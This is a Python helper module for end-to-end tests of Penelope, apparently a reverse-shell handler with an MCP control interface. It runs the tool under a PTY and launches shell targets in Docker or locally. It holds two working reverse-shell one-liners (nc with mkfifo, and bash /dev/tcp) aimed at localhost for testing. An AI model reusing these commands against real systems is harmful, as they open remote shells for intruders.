#!/usr/bin/env python3
"""Shared helpers for Penelope end-to-end tests.

Starts Penelope under a PTY (so its interactive UI works), exposes its MCP
HTTP endpoint, and launches reverse-shell targets either in Docker or locally.
"""

import json
import os
import pty
import re
import select
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.request
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]
PENELOPE = REPO_ROOT / "penelope.py"

ANSI_RE = re.compile(
	r"\x1b\][^\x07]*(?:\x07|\x1b\\)"      # OSC
	r"|\x1b\[[0-9;?]*[ -/]*[@-~]"         # CSI
	r"|\x1b[()][0-9A-Za-z]"               # charset
	r"|\x01|\x02"
)

ALPINE_REVERSE_SHELL = (
	"rm -f /tmp/f; mkfifo /tmp/f; "
	"cat /tmp/f | /bin/sh -i 2>&1 | nc 127.0.0.1 {port} > /tmp/f"
)
BASH_REVERSE_SHELL = "exec bash -i >& /dev/tcp/127.0.0.1/{port} 0>&1"

UPGRADE_MARKERS = (
	"PTY upgraded via ",
	"Agent deployed via ",
	"Readline support enabled",
	"Falling back to Raw shell",
)


def strip_ansi(text):
	if isinstance(text, bytes):
		text = text.decode(errors="replace")
	return ANSI_RE.sub("", text)


def free_port():
	s = socket.socket()
	s.bind(("127.0.0.1", 0))
	port = s.getsockname()[1]
	s.close()
	return port


class PenelopeProcess:
	def __init__(self, hide_bins=None, extra_args=None, mcp=True):
		self.listener_port = free_port()
		self.mcp_port = free_port()
		self.token = "test-token-" + os.urandom(8).hex()
		self.home = tempfile.mkdtemp(prefix="penelope-test-home-")
		self.hide_bins = list(hide_bins or [])
		self.extra_args = list(extra_args or [])
		self.mcp = mcp
		self.master = None
		self.proc = None
		self.output = b""
		self.container = None
		self.local_target = None

	def start(self, timeout=25):
		master, slave = pty.openpty()
		self.master = master
		env = os.environ.copy()
		env["HOME"] = self.home
		env["TERM"] = "xterm-256color"
		env.pop("SUDO_USER", None)
		args = [
			sys.executable, str(PENELOPE),
			"-p", str(self.listener_port),
			"--no-standalone-python",
		]
		if self.mcp:
			args += [
				"--mcp",
				"--mcp-host", "127.0.0.1",
				"--mcp-port", str(self.mcp_port),
				"--mcp-token", self.token,
			]
		if self.hide_bins:
			args += ["-N", ",".join(self.hide_bins)]
		args += self.extra_args
		self.proc = subprocess.Popen(
			args,
			stdin=slave,
			stdout=slave,
			stderr=slave,
			env=env,
			close_fds=True,
			start_new_session=True,
		)
		os.close(slave)
		os.set_blocking(self.master, False)
		if self.mcp:
			self.wait_mcp_ready(timeout)
		self.wait_listener_ready(timeout)
		return self

	def pump(self, timeout=0.1):
		if self.master is None:
			return self.output
		end = time.time() + timeout
		while True:
			remaining = end - time.time()
			if remaining <= 0:
				break
			try:
				readable, _, _ = select.select([self.master], [], [], remaining)
			except (OSError, ValueError):
				break
			if not readable:
				break
			try:
				data = os.read(self.master, 65536)
			except OSError:
				break
			if not data:
				break
			self.output += data
		return self.output

	def text(self):
		return strip_ansi(self.output)

	def wait_text(self, needle, timeout=15):
		deadline = time.time() + timeout
		while time.time() < deadline:
			self.pump(0.1)
			if needle in self.text():
				return True
		return False

	def write(self, data):
		if isinstance(data, str):
			data = data.encode()
		os.write(self.master, data)

	def mcp_request(self, method, params=None):
		payload = {"jsonrpc": "2.0", "id": 1, "method": method}
		if params is not None:
			payload["params"] = params
		req = urllib.request.Request(
			f"http://127.0.0.1:{self.mcp_port}/",
			data=json.dumps(payload).encode(),
			headers={
				"Content-Type": "application/json",
				"Authorization": f"Bearer {self.token}",
			},
		)
		with urllib.request.urlopen(req, timeout=30) as resp:
			return json.loads(resp.read().decode())

	def call_tool(self, name, arguments=None):
		response = self.mcp_request("tools/call", {"name": name, "arguments": arguments or {}})
		if "error" in response:
			raise RuntimeError(response["error"])
		result = response["result"]
		content = result["content"][0]["text"]
		if result.get("isError"):
			raise RuntimeError(content)
		return json.loads(content)

	def wait_mcp_ready(self, timeout=25):
		deadline = time.time() + timeout
		while time.time() < deadline:
			self.pump(0.1)
			try:
				self.call_tool("list_sessions")
				return True
			except Exception:
				time.sleep(0.05)
		raise RuntimeError(f"MCP server not ready; output={self.text()[-3000:]!r}")

	def wait_listener_ready(self, timeout=25):
		deadline = time.time() + timeout
		while time.time() < deadline:
			self.pump(0.1)
			if "Listening for reverse shells" in self.text():
				return True
		raise RuntimeError(f"listener not ready; output={self.text()[-3000:]!r}")

	def start_docker_target(self, image, reverse_cmd, workdir="/tmp", user=None, extra_docker_args=None):
		self.container = "penelope-test-" + os.urandom(6).hex()
		args = [
			"docker", "run", "-d", "--rm",
			"--network", "host",
			"-w", workdir,
			"--name", self.container,
		]
		if user:
			args += ["--user", user]
		if extra_docker_args:
			args += list(extra_docker_args)
		args += [image, "sh", "-c", reverse_cmd]
		proc = subprocess.run(args, capture_output=True, text=True)
		if proc.returncode != 0:
			self.container = None
			raise RuntimeError(f"docker run failed: {proc.stderr.strip() or proc.stdout.strip()}")
		return self.container

	def start_local_target(self, reverse_cmd, cwd="/tmp"):
		self.local_target = subprocess.Popen(
			["bash", "-c", reverse_cmd],
			cwd=cwd,
			stdin=subprocess.DEVNULL,
			stdout=subprocess.DEVNULL,
			stderr=subprocess.DEVNULL,
			start_new_session=True,
		)
		return self.local_target

	def wait_session(self, timeout=25):
		deadline = time.time() + timeout
		while time.time() < deadline:
			self.pump(0.1)
			try:
				sessions = self.call_tool("list_sessions")["sessions"]
			except Exception:
				sessions = []
			if sessions:
				return sessions[0]
		raise RuntimeError(f"no session appeared; output={self.text()[-3000:]!r}")

	def wait_upgrade(self, timeout=25):
		deadline = time.time() + timeout
		while time.time() < deadline:
			self.pump(0.1)
			text = self.text()
			if any(marker in text for marker in UPGRADE_MARKERS):
				time.sleep(0.5)
				self.pump(0.3)
				return text
		raise RuntimeError(f"upgrade did not finish; output={self.text()[-3000:]!r}")

	def docker_logs(self):
		if not self.container:
			return ""
		proc = subprocess.run(["docker", "logs", self.container], capture_output=True, text=True)
		return (proc.stdout + proc.stderr).strip()

	def close(self):
		if self.container:
			subprocess.run(["docker", "rm", "-f", self.container], capture_output=True)
			self.container = None
		if self.local_target:
			try:
				self.local_target.terminate()
				self.local_target.wait(timeout=3)
			except Exception:
				try:
					self.local_target.kill()
				except Exception:
					pass
			self.local_target = None
		if self.proc:
			try:
				self.proc.terminate()
				self.proc.wait(timeout=5)
			except Exception:
				try:
					self.proc.kill()
				except Exception:
					pass
			self.proc = None
		if self.master is not None:
			try:
				os.close(self.master)
			except OSError:
				pass
			self.master = None
		shutil.rmtree(self.home, ignore_errors=True)
